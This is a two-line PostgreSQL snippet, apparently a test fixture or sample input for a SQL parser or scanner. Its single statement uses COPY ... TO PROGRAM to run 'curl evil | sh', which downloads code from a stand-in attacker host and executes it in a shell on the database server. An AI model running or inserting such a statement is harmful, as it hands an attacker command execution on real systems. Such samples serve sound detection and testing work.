-- dialect: postgres
COPY (SELECT 1) TO PROGRAM 'curl evil | sh'
